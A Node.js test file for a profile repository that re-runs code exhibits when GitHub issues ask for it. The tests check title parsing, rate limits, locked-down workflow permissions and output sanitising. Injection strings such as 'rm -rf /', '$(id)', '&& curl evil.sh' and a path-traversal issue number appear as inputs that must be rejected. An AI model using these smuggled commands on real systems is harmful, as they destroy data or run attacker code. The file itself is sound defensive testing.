// The rules that decide what this profile says. Each test names the promise it protects.
import assert from 'node:assert/strict';
import { execFile } from 'node:child_process';
import { mkdirSync, mkdtempSync, readFileSync, readdirSync, rmSync, writeFileSync } from 'node:fs';
import { createServer } from 'node:http';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { test } from 'node:test';
import { parse } from 'yaml';
import { answer } from '../../exhibits/answer.mjs';
import { hear, limit, LIMITS } from '../../exhibits/hear.mjs';
import { counts } from '../../exhibits/parse.mjs';
import { clean, say } from '../../exhibits/record.mjs';
import { good, resultOf } from '../../profile/state.mjs';
import { readJson } from '../../build/content.mjs';
import { compareSentence } from '../../site/js/grounding.js';
import { approved, copy, fingerprint } from '../../profile/approval.mjs';
import { evaluate } from '../eval/retrieval.mjs';
import { runCoupled, runDeclared } from '../../site/lab/apps.js';
import { due, tally } from '../../site/lab/due.js';
import { examples, filter } from '../../site/lab/filter.js';
const { exhibits } = readJson('exhibits/exhibits.json'), { proofs } = readJson('proofs/proofs.json'), excerpts = readJson('proofs/excerpts.json');
const page = (f) => readFileSync(new URL(`../../${f}`, import.meta.url), 'utf8');
const at = (iso, exhibit = 3) => ({ runs: [{ exhibit, where: 'github', at: iso, commit: exhibits.find((e) => e.id === exhibit).commit, intact: { ok: true, passed: 5, failed: 0 }, sabotaged: { noticed: true, failed: 3 } }] });

test('only an exact issue title starts a run, and only its digit survives', () => {
  const h = (t) => hear(t, exhibits).ask;
  assert.equal(h('Re-run exhibit 3'), 'run'); assert.equal(h('  re-run exhibit 3 '), 'run'); assert.equal(h('Re-run exhibit 9'), 'unknown');
  for (const t of ['Re-run exhibit 3; rm -rf /', 'Re-run exhibit $(id)', 'Re-run exhibit ${{ secrets.X }}', 'Re-run exhibit 3 https://github.com/evil/x', 'Please re-run exhibit 3', 'Re-run exhibit 33', '', 'Re-run exhibit 3\nask=run', 'Re-run exhibit 3\nlist=[1,2,3]', 'Objection to claim 2']) assert.equal(h(t), 'none', t);
  assert.deepEqual(Object.keys(hear('Re-run exhibit 3', exhibits)), ['ask', 'exhibit']);
});
test('the limits hold, cannot be dodged by renaming an issue, and fail closed', () => {
  const now = Date.parse('2026-12-23T12:00Z'), run = (number, actor = 'a', conclusion = 'success') => ({ number, actor, conclusion }), of = (runs, more = {}) => limit({ number: 1000, actor: 'a', history: { total: runs.length, runs }, earlier: null, now, ...more }).ask;
  assert.equal(of([]), 'run'); assert.equal(of([run(1), run(2)]), 'run'); assert.equal(of([run(1), run(2), run(3)]), 'enough');
  assert.equal(of([run(1), run(2), run(3, 'a', 'skipped')]), 'run', 'an ordinary issue does not count');
  assert.equal(of([run(1, 'a', null), run(2, 'a', null), run(3, 'a', null)]), 'enough', 'runs still in progress count');
  assert.equal(of([run(1001), run(1002), run(1003)]), 'run', 'of many at once, the first are served');
  assert.equal(of(Array.from({ length: LIMITS.everyonePerDay }, (_, i) => run(i, `p${i}`))), 'busy');
  assert.equal(limit({ number: 9, actor: 'a', history: null, earlier: null, now }).ask, 'busy', 'no answer from GitHub means no run');
  assert.equal(limit({ number: 900, actor: 'a', history: { total: 500, runs: Array.from({ length: 100 }, (_, i) => run(i, 'x', 'skipped')) }, earlier: null, now }).ask, 'busy', 'a flood cannot push old runs out of sight');
  assert.deepEqual(of([], { earlier: { issue: 7, at: '2026-12-23T11:30Z' } }), 'recent'); assert.equal(of([], { earlier: { issue: 7, at: '2026-12-23T10:30Z' } }), 'run');
});
test('the answer never repeats a visitor, and a failure stays open', () => {
  const x = exhibits[2], ok = { exhibit: 3, repo: x.repo, commit: x.commit, intact: { ok: true, passed: 5, failed: 0, seconds: 2 }, sabotaged: { noticed: true, passed: 2, failed: 3, seconds: 2 } }, a = (more) => answer({ ask: 'run', exhibit: '3', earlier: '', result: 'success', results: [ok], exhibits, ...more });
  assert.deepEqual([a().close, a().labels], [true, ['exhibit-3', 'held']]); assert.match(a().text, /5 passed[\s\S]*3 failed\. The tests noticed/);
  assert.deepEqual([a({ results: [{ ...ok, intact: { ...ok.intact, ok: false } }] }).close, a({ results: [{ ...ok, sabotaged: { noticed: false } }] }).labels[1]], [false, 'failed']);
  assert.equal(a({ results: [], result: 'failure' }).close, false); assert.equal(a({ results: [], result: 'cancelled' }).close, true);
  assert.doesNotMatch(a({ ask: 'recent', earlier: '7 @everyone' }).text, /@/);
});
// What the workflows are allowed to be. These fail if someone later gives the visitor's path more than it has now.
const flows = Object.fromEntries(readdirSync(new URL('../../.github/workflows/', import.meta.url)).map((f) => [f, parse(readFileSync(new URL(`../../.github/workflows/${f}`, import.meta.url), 'utf8'))]));
const steps = (w) => Object.values(w.jobs).flatMap((j) => j.steps ?? []);
test('no workflow a visitor can start is able to change this repository', () => {
  const OWNERS = new Set(['schedule', 'workflow_dispatch', 'push', 'workflow_run', 'workflow_call']);
  for (const [f, w] of Object.entries(flows)) {
    const on = Object.keys(typeof w.on === 'string' ? { [w.on]: 1 } : w.on), visitors = on.some((e) => !OWNERS.has(e));
    assert.ok(!on.some((e) => /^pull_request/.test(e)), `${f}: code from a fork must never run here`);
    assert.ok(w.permissions && Object.values(w.permissions).every((v) => v === 'read'), `${f}: starts with read access at most`);
    for (const [name, j] of Object.entries(w.jobs)) if (visitors) { assert.ok(j.permissions, `${f} ${name}`); assert.deepEqual(Object.entries(j.permissions).filter(([k, v]) => v !== 'read' && k !== 'issues'), [], `${f} ${name}`); }
  }
  assert.deepEqual(Object.keys(flows['visitor.yml'].on), ['issues']);
  assert.deepEqual(flows['site.yml'].on.workflow_run.workflows, ['Record'], 'a visitor cannot trigger publishing');
  const writers = Object.entries(flows).flatMap(([f, w]) => Object.entries(w.jobs).filter(([, j]) => j.permissions?.contents === 'write').map(([n]) => `${f} ${n}`));
  assert.deepEqual(writers, ['record.yml record']);
});
test('the job that runs other code has no write access, no secrets and no visitor text', () => {
  const { run } = flows['exhibit.yml'].jobs; assert.deepEqual(run.permissions, { contents: 'read' }); assert.ok(run['timeout-minutes'] <= 20);
  for (const [f, w] of Object.entries(flows)) for (const s of steps(w)) {
    assert.doesNotMatch(JSON.stringify(s), /secrets\./, f); assert.doesNotMatch(s.run ?? '', /\$\{\{/, `${f}: no expression inside a command`); assert.doesNotMatch(s.uses ?? '', /cache/, `${f}: no cache, so nothing can be poisoned`);
    if (s.uses && !s.uses.startsWith('./')) assert.match(s.uses, /@[0-9a-f]{40}$/, `${f}: ${s.uses} is not pinned`);
    if (/checkout/.test(s.uses ?? '')) assert.equal(s.with['persist-credentials'], false, f);
    if (/setup-node/.test(s.uses ?? '')) assert.equal(s.with['package-manager-cache'], false, f);
  }
  assert.doesNotMatch(JSON.stringify(flows), /event\.issue\.body|event\.comment|pull_request_target/);
});
test('test counts are read from each runner', () => {
  assert.deepEqual(counts('ℹ tests 9\nℹ pass 7\nℹ fail 2'), { passed: 7, failed: 2 });
  assert.deepEqual(counts('test result: ok. 25 passed; 0 failed;\ntest result: FAILED. 0 passed; 1 failed;'), { passed: 25, failed: 1 });
  assert.deepEqual(counts('      Tests  1 failed | 20 passed (21)'), { passed: 20, failed: 1 });
  assert.deepEqual(counts('nothing'), { passed: null, failed: null });
});
test('a result file cannot smuggle anything into the record', () => {
  const r = clean({ exhibit: 3, repo: 'evil/x', commit: 'bad', at: '1999', intact: { ok: 'yes', passed: '<b>', failed: -1, note: 'x' }, sabotaged: 'no' }, exhibits, { now: new Date('2026-12-23T12:00Z') });
  assert.deepEqual(r, { exhibit: 3, repo: exhibits[2].repo, commit: exhibits[2].commit, at: '2026-12-23T12:00Z', intact: { ok: false, passed: null, failed: null, seconds: null }, sabotaged: null, where: 'github' });
  assert.equal(clean({ exhibit: 99 }, exhibits), null); assert.equal(clean(null, exhibits), null);
});
test('a proof is drawn only from a run that passed and also caught the broken line, at the commit on the page', () => {
  const x = exhibits[2], a = at('2026-12-21T05:00Z').runs[0], b = { ...a, at: '2026-12-28T05:00Z' };
  assert.equal(resultOf(x, { runs: [a, b] }).at, b.at);
  assert.equal(resultOf(x, { runs: [a, { ...b, intact: { ok: false, passed: 4, failed: 1 } }] }).at, a.at, 'the page keeps the last good run, and its date');
  assert.equal(resultOf(x, { runs: [{ ...a, sabotaged: { noticed: false, failed: 0 } }] }), null); assert.equal(resultOf(x, { runs: [{ ...a, commit: 'f'.repeat(40) }] }), null); assert.equal(resultOf(x, { runs: [] }), null);
});
test('every number on the profile is in the record', () => {
  const record = readJson('record/runs.json'), front = page('README.md');
  assert.equal(proofs.length, exhibits.length);
  for (const p of proofs) {
    const r = resultOf(exhibits.find((e) => e.id === p.id), record), own = page(`proofs/${p.slug}.md`);
    assert.ok(good(r), p.name); assert.ok(front.includes(`${p.proves} As written: ${p.holds}. ${r.intact.passed} tests pass. One line broken: ${p.broken} ${r.sabotaged.failed} test`), p.name); assert.ok(front.includes(`caught it. Shown with: ${p.shown}.`), `${p.name}: the front page says how far the test reaches`);
    if (r.intact.measured) { const [m, of] = r.intact.measured, b = r.sabotaged.measured; assert.ok(m === of && p.proves.startsWith(`All ${m} `) && p.holds.startsWith(`${m} of ${of} `) && p.broken.includes(`${of - b[0]} of the ${of} `), `${p.name}: what it measured`); }
    assert.ok(own.includes(`${r.intact.passed} pass`) && own.includes(`${r.sabotaged.failed} fail`), p.name); assert.ok(p.shown, `${p.name}: says what it was shown with`);
  }
});
test('a page names every test that caught the broken line', () => {
  for (const p of proofs) { const x = exhibits.find((e) => e.id === p.id), e = excerpts[p.id]; assert.ok(e.implementation.code && e.test.code, p.name); assert.match(x.commit, /^[0-9a-f]{40}$/); assert.equal(p.tests.length, resultOf(x, readJson('record/runs.json')).sabotaged.failed, p.name); }
});
test('a lost test is reported as lost', () => { assert.match(say({ exhibit: 3, repo: 'a/b', commit: 'c'.repeat(40), intact: { ok: false, passed: 1, failed: 4, seconds: 2 } }, exhibits[2]), /test failed.*stays open/s); });
test('the search finds the questions on the page and declines what is not on record', () => {
  const r = evaluate('interrogation'); assert.equal(r.top3, r.inScope); assert.equal(r.declined, r.outOfScope); assert.ok(evaluate('holdout').top3 >= 23);
});
const record = 'Physical devices. It was tested with a real MQTT broker and simulated devices. No physical hardware has been tested. It is published on npm as @appport/physical.';
test('the wording comparison notices new words and turned-around sentences', () => {
  const ok = (s) => compareSentence(s, record).alike;
  assert.ok(ok('It was tested with a real MQTT broker and simulated devices.')); assert.ok(ok('No physical hardware has been tested.'));
  for (const s of ['Yes, it was tested on real hardware.', 'Physical hardware has been tested.', 'It was tested with a real MQTT broker by Siemens.', 'It was tested with 40 simulated devices.', 'Yes.']) assert.ok(!ok(s), s);
});
test('a model answer is never presented as checked', () => {
  const shown = ['site/js/interrogate.js', 'site/interrogate.html', 'build/build.mjs', 'knowledge/this-assistant.md'].map(page).join('\n').toLowerCase();
  for (const w of ['fact-check', 'fact check', 'verified by', 'struck out', 'supported by the record', 'matches the record']) assert.ok(!shown.includes(w), w);
  assert.match(shown, /nothing here can tell you whether these sentences are true/); assert.match(shown, /unverified/);
});
test('nothing is published until the exact words are approved', () => {
  const words = copy(), approval = readJson('profile/approval.json');
  assert.equal(approved(), approval.sha256 === fingerprint(words) && Boolean(approval.approvedBy)); assert.equal(approved(`${words} `), false, 'one changed character needs a new approval');
  for (const f of ['README.md', ...proofs.map((p) => `proofs/${p.slug}.md`)]) assert.equal(/Draft for review/.test(page(f)), !approved(), f);
  for (const p of proofs) for (const k of ['proves', 'idea', 'how', 'broken', 'holds', 'shown']) assert.ok(words.includes(p[k]), `${p.name}: ${k}`);
  const flat = (t) => t.toLowerCase().replace(/<[^>]+>|\]\([^)]*\)/g, ' ').replace(/[^\p{L}\p{N}]+/gu, ' ').trim(), whole = flat(words);
  for (const l of page('README.md').split('\n').filter((x) => /^[A-Z]/.test(x))) assert.ok(whole.includes(flat(l)), l);
});
test('coupling: the declared version loses only what depends on the missing part', () => {
  const n = (rows) => rows.filter((r) => r.ok).length, base = { storage: 'table', identity: true, currency: true, notify: true };
  assert.deepEqual([n(runCoupled(base)), n(runDeclared(base))], [4, 4]);
  assert.deepEqual([n(runCoupled({ ...base, currency: false })), n(runDeclared({ ...base, currency: false }))], [0, 3]);
  assert.deepEqual([n(runCoupled({ ...base, storage: 'document' })), n(runDeclared({ ...base, storage: 'document' }))], [2, 4]);
});
test('due dates: the code answers or refuses, and never guesses', () => {
  assert.equal(due('Invoice dated 14 March 2026, net 30.').date, '2026-04-13'); assert.equal(due('2024-02-28 net 1').date, '2024-02-29');
  for (const t of ['03/04/2026 net 30', '31 February 2026 net 5', 'net 30', '14 March 2026, payable two weeks after we ship', '14 March 2026, due 30 days after delivery']) assert.equal(due(t).ok, false, t);
  assert.deepEqual(tally(['a', 'b', 'a\nmore']), [['a', 2], ['b', 1]]);
});
test('the Randy filter quotes the visitor and admits when it finds nothing', () => {
  for (const [name, text] of Object.entries(examples)) for (const f of filter(text).findings) for (const q of f.quotes) assert.ok(text.toLowerCase().includes(q), `${name}: ${q}`);
  const kinds = filter(examples['A support agent that does everything']).findings.map((f) => f.kind);
  for (const k of ['assumption', 'evidence', 'complexity', 'deterministic', 'uncertainty', 'ownership']) assert.ok(kinds.includes(k), k);
  assert.equal(filter('We tested a small form with 12 people. Postgres stores what they type.').findings.length, 0);
});
test('no file that visitors can see holds an address or a key', () => { for (const f of ['README.md', 'proofs/bx.md', 'docs/how-it-works.md']) assert.doesNotMatch(readFileSync(new URL(`../../${f}`, import.meta.url), 'utf8'), /[\w.]+@[\w-]+\.com/); });

// The visitor's path from issue to answer, against a stand-in for GitHub. It has not run on GitHub: that needs the default branch.
test('rehearsal: from a stranger\'s issue to the answer, with nothing written but that', async () => {
  const calls = [], runs = [], labelled = []; const day = (h) => new Date(Date.now() - h * 3600_000).toISOString();
  const server = createServer((req, res) => {
    let body = ''; req.on('data', (d) => { body += d; }); req.on('end', () => {
      const u = new URL(req.url, 'http://x'); calls.push([req.method, u.pathname, body && JSON.parse(body)]);
      const reply = u.pathname.endsWith('/runs') ? { total_count: runs.length, workflow_runs: runs } : u.pathname.endsWith('/issues') ? labelled.filter((i) => u.searchParams.get('labels') === i.label) : {};
      res.end(JSON.stringify(reply));
    });
  });
  await new Promise((ok) => server.listen(0, '127.0.0.1', ok));
  const dir = mkdtempSync(join(tmpdir(), 'visitor-')), root = new URL('../../', import.meta.url), env = { PATH: process.env.PATH, GH_TOKEN: 'x', GITHUB_REPOSITORY: 'a/b', GITHUB_SERVER_URL: 'https://github.com', GITHUB_RUN_ID: '5', GITHUB_API_URL: `http://127.0.0.1:${server.address().port}`, GITHUB_RUN_NUMBER: '50', GITHUB_EVENT_PATH: join(dir, 'event.json') };
  const node = (args, more = {}) => new Promise((ok, no) => execFile(process.execPath, args, { cwd: root, env: { ...env, ...more } }, (e, out, err) => (e ? no(new Error(err)) : ok(out))));
  const open = async (title, login = 'stranger') => { writeFileSync(env.GITHUB_EVENT_PATH, JSON.stringify({ issue: { number: 12, title, body: 'exhibit: 1; $(id)', user: { login } } })); return Object.fromEntries((await node(['exhibits/hear.mjs'])).trim().split('\n').map((l) => l.split(/=(.*)/s).slice(0, 2))); };
  const finish = async (h, result) => { calls.length = 0; const out = join(dir, 'r'); rmSync(out, { recursive: true, force: true }); mkdirSync(out); if (result) writeFileSync(join(out, 'x.json'), JSON.stringify(result)); await node(['exhibits/answer.mjs', out], { ASK: h.ask, EXHIBIT: h.exhibit, EARLIER: h.earlier, RESULT: result ? 'success' : 'skipped', ISSUE: '12' }); return calls; };
  try {
    let h = await open('Re-run exhibit 6'); assert.deepEqual([h.ask, h.list], ['run', '[6]']); assert.ok(calls.every(([m]) => m === 'GET'));
    let sent = await finish(h, { exhibit: 6, repo: 'evil/x', intact: { ok: true, passed: 195, failed: 0, seconds: 9, note: '@everyone' }, sabotaged: { noticed: true, failed: 4, passed: 191 } });
    assert.deepEqual(sent.map(([m, p]) => `${m} ${p}`), ['POST /repos/a/b/issues/12/comments', 'POST /repos/a/b/issues/12/labels', 'PATCH /repos/a/b/issues/12']); assert.match(sent[0][2].body, /195 passed.*4 failed/s); assert.doesNotMatch(sent[0][2].body, /everyone|evil/);
    sent = await finish(h, { exhibit: 6, intact: { ok: false, passed: 190, failed: 5, seconds: 9 } }); assert.equal(sent.length, 2, 'a failure is not closed'); assert.deepEqual(sent[1][2].labels, ['exhibit-6', 'failed']);
    labelled.push({ number: 11, created_at: day(0.2), label: 'exhibit-6' }); h = await open('Re-run exhibit 6'); assert.deepEqual([h.ask, h.earlier, h.list], ['recent', '11', '[]']); assert.match((await finish(h))[0][2].body, /#11/);
    for (let i = 1; i <= 3; i++) runs.push({ run_number: i, actor: { login: 'stranger' }, conclusion: 'success' });
    assert.equal((await open('Re-run exhibit 5')).ask, 'enough'); assert.equal((await open('Re-run exhibit 5', 'someone-else')).ask, 'run');
    assert.equal((await open('Re-run exhibit 5 && curl evil.sh')).ask, 'none');
  } finally { server.close(); }
  await assert.rejects(node(['exhibits/answer.mjs', dir], { ASK: 'run', EXHIBIT: '6', ISSUE: '12/../../x' }), /not an issue/);
  { const out = await node(['exhibits/hear.mjs'], { GITHUB_EVENT_PATH: (writeFileSync(env.GITHUB_EVENT_PATH, JSON.stringify({ issue: { title: 'Re-run exhibit 5', user: { login: 'a' } } })), env.GITHUB_EVENT_PATH) }); assert.match(out, /ask=busy/, 'when GitHub does not answer, nothing runs'); }
  rmSync(dir, { recursive: true, force: true });
});

test('the profile speaks in the first person only in the sentences that Randy Kendel wrote', () => {
  const written = ["I'm Randy Kendel. I founded [Boundry](https://boundry.company), and I build systems that turn intent into working software.", 'Cross-examine me.'];
  const pages = ['README.md', ...readdirSync('proofs').filter((f) => f.endsWith('.md')).map((f) => `proofs/${f}`), ...readdirSync('docs').filter((f) => f.endsWith('.md')).map((f) => `docs/${f}`)];
  for (const f of pages) {
    // Code and test names belong to the repositories they are quoted from.
    let text = readFileSync(f, 'utf8').replace(/```[\s\S]*?```/g, '').replace(/`[^`\n]*`/g, '');
    for (const w of written) text = text.replaceAll(w, '');
    assert.deepEqual(text.match(/.{0,40}\b(?:I|I['’](?:m|ve|d|ll)|me|my|mine|myself)\b.{0,40}/g), null, f);
  }
});
